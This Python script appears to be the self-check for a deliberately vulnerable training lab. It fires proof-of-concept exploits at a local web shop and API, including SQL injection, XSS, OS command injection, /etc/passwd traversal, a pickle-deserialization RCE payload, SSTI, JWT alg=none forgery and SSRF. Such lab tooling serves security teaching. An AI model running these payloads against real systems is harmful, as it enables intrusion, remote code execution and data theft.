#!/usr/bin/env python3
"""Self-test: fires one proof-of-concept per runtime vuln and reports PASS/FAIL.

Run after `docker compose up`:  python3 scripts/verify.py
Use before a demo to confirm the lab is in a vulnerable state (e.g. not reset or
accidentally patched). Only targets localhost by default.
"""
import base64
import json
import os
import pickle
import sys

import requests

WEB = os.environ.get("WEB_URL", "http://127.0.0.1:8080")
API = os.environ.get("API_URL", "http://127.0.0.1:8081")
# Addresses as seen from INSIDE the lab network (used for SSRF payloads).
# Defaults match docker-compose service names; override when running natively.
WEB_INTERNAL = os.environ.get("WEB_INTERNAL", "http://web:8080")
API_INTERNAL = os.environ.get("API_INTERNAL", "http://api:8081")
PARTNER_INTERNAL = os.environ.get("PARTNER_INTERNAL", "http://partner:9000")
results = []


def check(vid, name, fn):
    try:
        ok, detail = fn()
    except Exception as exc:  # noqa: BLE001
        ok, detail = False, f"error: {exc}"
    results.append(ok)
    print(f"[{'PASS' if ok else 'FAIL'}] {vid:<8} {name:<42} {detail}")


def b64url(d):
    return base64.urlsafe_b64encode(d).rstrip(b"=").decode()


# ------------------------------------------------------------------ web
def w01():
    r = requests.get(f"{WEB}/search", params={"q": "' UNION SELECT id,username,password,email FROM users--"})
    return "Adm1n!2024" in r.text, "dumped admin password via UNION"


def w02():
    p = "<script>alert('xss-demo')</script>"
    r = requests.get(f"{WEB}/search", params={"q": p})
    return p in r.text, "payload reflected unescaped"


def w03():
    s = requests.Session()
    s.post(f"{WEB}/login", data={"username": "admin'--", "password": "x"})
    r = s.get(f"{WEB}/")
    return "Logout (admin)" in r.text, "logged in as admin without password"


def w04():
    s = requests.Session()
    p = "<img src=x onerror=alert(document.cookie)>"
    s.post(f"{WEB}/product/2", data={"body": p})
    return p in s.get(f"{WEB}/product/2").text, "stored payload served to all visitors"


def w05():
    s = requests.Session()
    s.post(f"{WEB}/login", data={"username": "alice", "password": "alice123"})
    r = s.get(f"{WEB}/orders/1002")
    return "bob@lumen.test" in r.text, "alice read bob's order + address"


def w06():
    r = requests.get(f"{WEB}/tools/fetch-image", params={"url": f"{API_INTERNAL}/api/v0/users"})
    return "ssn" in r.text, "server fetched internal-only URL"


def w07():
    r = requests.get(f"{WEB}/tools/ping", params={"host": "localhost; id"})
    return "uid=" in r.text, "executed `id` on the server"


def w08():
    r = requests.get(f"{WEB}/download", params={"file": "../../../../../../etc/passwd"})
    return "root:" in r.text, "read /etc/passwd"


def w10():
    r = requests.get(f"{WEB}/redirect", params={"next": "https://evil.example"}, allow_redirects=False)
    return r.headers.get("Location") == "https://evil.example", "302 to attacker domain"


class RCE:
    def __reduce__(self):
        return (eval, ("['pwned-' + __import__('os').popen('id -un').read().strip()]",))


def w11():
    cookie = base64.b64encode(pickle.dumps(RCE())).decode()
    r = requests.get(f"{WEB}/cart", cookies={"cart": cookie})
    return "pwned-" in r.text, "pickle cookie executed code"


def w12():
    r = requests.get(f"{WEB}/debug/env")
    return "secret_key" in r.text, "env + secret key exposed"


def w13():
    r = requests.get(f"{WEB}/gift-preview", params={"msg": "{{7*7}}"})
    return "49" in r.text, "{{7*7}} evaluated server-side"


# ------------------------------------------------------------------ api
def token(email, pw):
    return requests.post(f"{API}/api/v1/auth/login", json={"email": email, "password": pw}).json()["token"]


def a01():
    t = token("alice@lumen.test", "alice123")
    r = requests.get(f"{API}/api/v1/accounts/503", headers={"Authorization": f"Bearer {t}"})
    return r.ok and r.json().get("owner_id") == 1, "alice read admin's account 503"


def a02():
    h = b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    p = b64url(json.dumps({"sub": 1, "role": "admin"}).encode())
    r = requests.get(f"{API}/api/v1/users/me", headers={"Authorization": f"Bearer {h}.{p}."})
    return r.ok and r.json().get("role") == "admin", "unsigned alg=none token accepted"


def a03():
    t = token("bob@lumen.test", "bob123")
    hdr = {"Authorization": f"Bearer {t}"}
    r = requests.patch(f"{API}/api/v1/users/me", json={"role": "admin"}, headers=hdr)
    ok = r.json().get("role") == "admin" and "ssn" in r.json()
    requests.patch(f"{API}/api/v1/users/me", json={"role": "customer"}, headers=hdr)  # reset
    return ok, "bob self-promoted to admin; SSN in response"


def a04():
    t = token("alice@lumen.test", "alice123")
    r = requests.get(f"{API}/api/v1/accounts/501/transactions", params={"limit": 100000},
                     headers={"Authorization": f"Bearer {t}"})
    return r.json()["count"] > 100, f"returned {r.json()['count']} rows (spec max 100)"


def a04b():
    codes = [requests.post(f"{API}/api/v1/auth/login",
                           json={"email": "admin@lumen.test", "password": f"guess{i}"}).status_code
             for i in range(30)]
    return 429 not in codes, "30 bad logins, never throttled"


def a05():
    t = token("alice@lumen.test", "alice123")
    r = requests.get(f"{API}/api/v1/admin/users", headers={"Authorization": f"Bearer {t}"})
    return r.ok and len(r.json()["users"]) >= 3, "customer called admin endpoint"


def a07():
    t = token("alice@lumen.test", "alice123")
    r = requests.post(f"{API}/api/v1/webhooks/test", json={"url": f"{WEB_INTERNAL}/debug/env"},
                      headers={"Authorization": f"Bearer {t}"})
    return '\\"env\\"' in r.text, "webhook pulled internal endpoint"


def a08():
    r = requests.get(f"{API}/api/v1/accounts/abc/transactions",
                     headers={"Origin": "https://evil.example"})
    return r.headers.get("Access-Control-Allow-Origin") == "https://evil.example", "origin reflected with credentials"


def a09():
    r = requests.get(f"{API}/api/v0/users")
    return r.ok and "password" in r.text, "undocumented v0 leaks users unauthenticated"


def a10():
    t = token("alice@lumen.test", "alice123")
    r = requests.post(f"{API}/api/v1/fx/convert",
                      json={"amount": 10, "rate_source": f"{PARTNER_INTERNAL}/compromised-rate"},
                      headers={"Authorization": f"Bearer {t}"})
    return "uid=" in r.text, "partner response eval'd -> RCE"


if __name__ == "__main__":
    print(f"Web: {WEB}   API: {API}\n")
    for vid, name, fn in [
        ("W01", "SQL injection (search)", w01), ("W02", "Reflected XSS", w02),
        ("W03", "SQLi login bypass", w03), ("W04", "Stored XSS (reviews)", w04),
        ("W05", "IDOR (orders)", w05), ("W06", "SSRF (image import)", w06),
        ("W07", "OS command injection", w07), ("W08", "Path traversal", w08),
        ("W10", "Open redirect", w10), ("W11", "Insecure deserialization", w11),
        ("W12", "Debug endpoint / info leak", w12), ("W13", "SSTI (gift note)", w13),
        ("A01", "BOLA (accounts)", a01), ("A02", "JWT alg=none", a02),
        ("A03", "Mass assignment + data exposure", a03), ("A04", "Unbounded page size", a04),
        ("A04b", "No login rate limit", a04b), ("A05", "BFLA (admin endpoint)", a05),
        ("A07", "SSRF (webhook test)", a07), ("A08", "CORS misconfig", a08),
        ("A09", "Shadow API v0", a09), ("A10", "Unsafe 3rd-party API consumption", a10),
    ]:
        check(vid, name, fn)
    print(f"\n{sum(results)}/{len(results)} exploits confirmed")
    sys.exit(0 if all(results) else 1)
